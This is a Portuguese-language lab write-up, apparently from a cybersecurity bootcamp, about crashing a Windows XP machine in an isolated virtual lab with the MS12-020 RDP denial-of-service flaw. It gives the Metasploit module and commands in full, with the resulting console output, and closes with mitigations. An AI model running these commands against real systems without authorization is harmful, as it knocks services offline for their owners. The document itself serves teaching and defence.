# 🛑 Laboratório de Segurança — Ataque de Negação de Serviço (DoS) no RDP do Windows

Laboratório prático feito em ambiente virtual e isolado, demonstrando como uma vulnerabilidade antiga do **Remote Desktop Protocol (RDP)** do Windows pode ser usada para derrubar uma máquina — e por que isso é mais sério do que parece à primeira vista.

> ⚠️ **Aviso:** laboratório 100% educacional, executado em máquinas virtuais próprias, isoladas em rede interna, sem nenhuma conexão com a internet ou com sistemas de terceiros. Replicar esse tipo de ataque contra qualquer sistema sem autorização explícita é **crime**.

---

## 🙋 Resumo para quem não é da área

Imagina que o RDP (Remote Desktop) é tipo a "portinha" que permite acessar o computador de outra pessoa à distância, como se você estivesse sentado na frente dele.

Nesse laboratório, a gente mandou um "pacote" malformado pra essa portinha de um Windows XP (de propósito, em uma máquina virtual de teste). O resultado? O serviço de acesso remoto quebrou, e a máquina **travou e reiniciou sozinha** — tudo isso com basicamente **um comando só**.

**Por que isso importa pra qualquer empresa?** Porque se isso acontecesse de verdade com um servidor ou computador de trabalho:
- Qualquer coisa que a pessoa estivesse fazendo e não tivesse salvo **seria perdida** (um documento, uma planilha, um sistema em uso);
- O serviço ficaria indisponível até alguém perceber e reiniciar tudo manualmente;
- Se fosse um servidor importante (ex: sistema de vendas, banco de dados, atendimento), a empresa poderia **parar de funcionar** por um tempo — e isso é prejuízo financeiro direto, além de dor de cabeça pra equipe de TI.

A boa notícia: essa falha específica é de **2012** e já tem correção há mais de 10 anos. O problema real não é "o RDP é inseguro", é **manter sistemas desatualizados e expostos sem proteção** — e é exatamente isso que esse laboratório mostra na prática, pra entender o risco e aprender a evitá-lo.

---

## 🎯 Objetivo do Laboratório

Estudar, em ambiente controlado, o comportamento do serviço de RDP de um host Windows diante de um ataque de **negação de serviço (DoS)**, entendendo:

- Como o serviço se comporta sob esse tipo de ataque;
- Quais evidências/indícios permitem identificar que o ataque aconteceu;
- Quais medidas evitam que isso aconteça em um ambiente real.

---

## 🧪 Ambiente do Laboratório

| Papel | Sistema | IP final (rede interna) | Observações |
|---|---|---|---|
| Atacante | Kali Linux | `192.168.56.x` | Terminal com Metasploit Framework |
| Alvo | Windows XP Professional x64 | `192.168.56.105` | RDP habilitado manualmente |

**Topologia:**
```
[Kali Linux - Atacante]  <--- rede Host-Only (192.168.56.0/24) --->  [Windows XP - Alvo, RDP ativo]
```

---

## 🗺️ Passo a passo do laboratório

### 1. Ativação do Remote Desktop no alvo

Antes de tudo, o RDP precisa estar ligado no Windows XP: `System Properties → aba Remote → "Allow users to connect remotely to this computer"`. Ao marcar essa opção, o próprio Windows libera automaticamente a porta **3389** no firewall.

### 2. Ajuste de rede: NAT → Host-Only

As VMs começaram em modo **NAT**, onde cada máquina fica isolada em sua própria sub-rede e não enxerga a outra diretamente. Para o ataque funcionar, as duas VMs precisavam estar na **mesma rede** — então o adaptador de rede de ambas foi trocado para **Host-Only**, colocando as duas na faixa `192.168.56.0/24`.

### 3. Troubleshooting: ping não respondia

Depois da troca, o `ping` para o Windows XP retornava **100% de perda de pacotes**. A causa era o **Firewall do Windows**, que por padrão bloqueia pacotes ICMP (ping) mesmo com a rede correta. Solução:

`Painel de Controle → Windows Firewall → Avançado → ICMP → Configurações → marcar "Allow incoming echo request"`

Depois disso, o ping passou a funcionar normalmente (0% de perda).

**📸 Imagem:** `imagens/01_baseline_pre_ataque.jpg`
![Estado inicial do ambiente](lab-dos-rdp-windows/lab-dos-rdp/imagens/01_baseline_pre_ataque.jpg)
*Ambiente antes do ataque: Windows XP respondendo normalmente (`ipconfig`), enquanto o módulo correto do Metasploit era localizado no Kali.*

### 4. Busca e seleção do módulo no Metasploit

No Kali, usando o `msfconsole`, foi feita uma busca por módulos relacionados a RDP:
```
msf > search rdp
```
Dentre os resultados, o módulo escolhido (orientado pelo professor) foi:
```
auxiliary/dos/windows/rdp/ms12_020_maxchannelids
```
Esse módulo explora a vulnerabilidade **MS12-020** (2012) — uma falha de *use-after-free* no tratamento de canais do RDP, que pode causar a queda do serviço (DoS) em versões antigas e sem patch do Windows.

### 5. Configuração do módulo

```
msf > use auxiliary/dos/windows/rdp/ms12_020_maxchannelids
msf auxiliary(...) > set rhosts 192.168.56.105
```

**📸 Imagem:** `imagens/02_modulo_configurado_rhosts.jpg`
![Módulo configurado](lab-dos-rdp-windows/lab-dos-rdp/imagens/02_modulo_configurado_rhosts.jpg)
*Módulo correto carregado e alvo (`rhosts`) definido como `192.168.56.105`.*

### 6. Execução do ataque

```
msf auxiliary(...) > run
```
O módulo enviou o pacote malformado ao serviço RDP (porta 3389) do alvo:

```
[*] Running module against 192.168.56.105
[*] 192.168.56.105:3389 - Sending MS12-020 Microsoft Remote Desktop Use-After-Free DoS
[*] 192.168.56.105:3389 - 210 bytes sent
[*] 192.168.56.105:3389 - Checking RDP status...
```

**📸 Imagem:** `imagens/03_execucao_dos_rdp.jpg`
![Execução do ataque](lab-dos-rdp-windows/lab-dos-rdp/imagens/03_execucao_dos_rdp.jpg)
*Momento do envio do pacote malicioso — a tela do Windows XP já começa a ficar preta, indicando que o serviço está travando.*

### 7. Resultado: serviço indisponível e reinicialização

Segundos depois, o Metasploit reportou que o host ficou inacessível:

```
[-] 192.168.56.105:3389 - Auxiliary failed: Rex::HostUnreachable
    The host (192.168.56.105:3389) was unreachable.
[*] Auxiliary module execution completed
```

E, do lado do Windows XP, a VM **reiniciou sozinha**, exibindo a tela de boot do sistema.

**📸 Imagem:** `imagens/04_host_unreachable_reboot.jpg`
![Host indisponível e reiniciando](lab-dos-rdp-windows/lab-dos-rdp/imagens/04_host_unreachable_reboot.jpg)
*O console confirma que o host ficou inacessível (`HostUnreachable`), e a VM alvo aparece na tela de boot — o ataque derrubou a máquina.*

### 8. Recuperação

Após o crash, o Windows XP voltou sozinho, carregando o desktop normalmente.

**📸 Imagem:** `imagens/05_recuperacao_pos_crash.jpg`
![Recuperação pós-crash](lab-dos-rdp-windows/lab-dos-rdp/imagens/05_recuperacao_pos_crash.jpg)
*Windows XP voltando ao ar após o reboot causado pelo ataque.*

---

## 💥 Qual foi o impacto, na prática?

| No laboratório | Em um ambiente real |
|---|---|
| A VM travou e reiniciou | Um servidor ou computador de trabalho reiniciaria sem aviso |
| Nenhuma perda real (ambiente de teste) | Qualquer trabalho não salvo seria perdido |
| Levou segundos para derrubar o serviço | Um sistema crítico ficaria indisponível até ser restabelecido |
| Um comando, sem necessidade de senha/login | Não é preciso "invadir" nada — só explorar um serviço exposto e desatualizado |

Esse é o ponto central de um ataque de **DoS**: diferente de um ataque de invasão, ele não rouba dados — ele torna o serviço **indisponível**, o que já é suficiente para gerar prejuízo (tempo parado, perda de dados não salvos, impacto na operação e na reputação da empresa).

---

## 🛡️ Como evitar que isso aconteça (mitigações)

- **Manter o sistema atualizado** — a vulnerabilidade usada aqui (MS12-020) tem correção da Microsoft desde 2012. Sistemas sem suporte (como Windows XP) nunca mais recebem patches, por isso são tão usados em laboratórios didáticos.
- **Nunca expor RDP diretamente à internet** — usar VPN para acesso remoto em vez de liberar a porta 3389 publicamente.
- **Firewall restritivo** — liberar RDP apenas para IPs/redes confiáveis.
- **Network Level Authentication (NLA)** — exige autenticação antes de estabelecer a sessão completa, reduzindo a superfície de ataque.
- **Monitoramento e alertas** — soluções de IDS/IPS e SIEM detectam tentativas de exploração e quedas anômalas de serviço.
- **Segmentação de rede** — isolar sistemas legados (que não podem ser atualizados) em redes separadas, sem acesso direto de fora.

---

## 🧠 Conceitos técnicos (aprofundamento)

**RDP (Remote Desktop Protocol):** protocolo proprietário da Microsoft, porta padrão TCP/3389, usado para acesso remoto à área de trabalho.

**Ataque de DoS (Denial of Service):** ataque cujo objetivo é tornar um serviço indisponível, geralmente explorando o esgotamento de recursos (CPU, memória, conexões) ou falhas no próprio protocolo — como foi o caso aqui.

**MS12-020:** boletim de segurança da Microsoft de março de 2012, relacionado a uma vulnerabilidade de *use-after-free* no processamento de pacotes do RDP, publicamente documentada há mais de uma década (CVE-2012-0002 / CVE-2012-0152), hoje sem qualquer utilidade contra sistemas atualizados.

---

## ✅ Conclusão

Esse laboratório mostrou, na prática, como uma vulnerabilidade antiga e já conhecida pode derrubar um serviço com muito pouco esforço — e por que "só é um sistema de teste" não deveria ser motivo pra ignorar esse tipo de risco em ambientes reais. A lição principal: **atualização de sistemas e exposição controlada de serviços** são, na maioria das vezes, a diferença entre um ambiente seguro e um incidente de segurança.

---

## 📚 Referências

- Documentação oficial da Microsoft sobre RDP
- Documentação do Kali Linux e do Metasploit Framework
- Boletim de segurança MS12-020 / CVE-2012-0002 / CVE-2012-0152 — base de dados NVD/MITRE
- Material de aula do Bootcamp de Cibersegurança da Dio + Aws: Técnicas de Exploração de Vulnerabilidades.
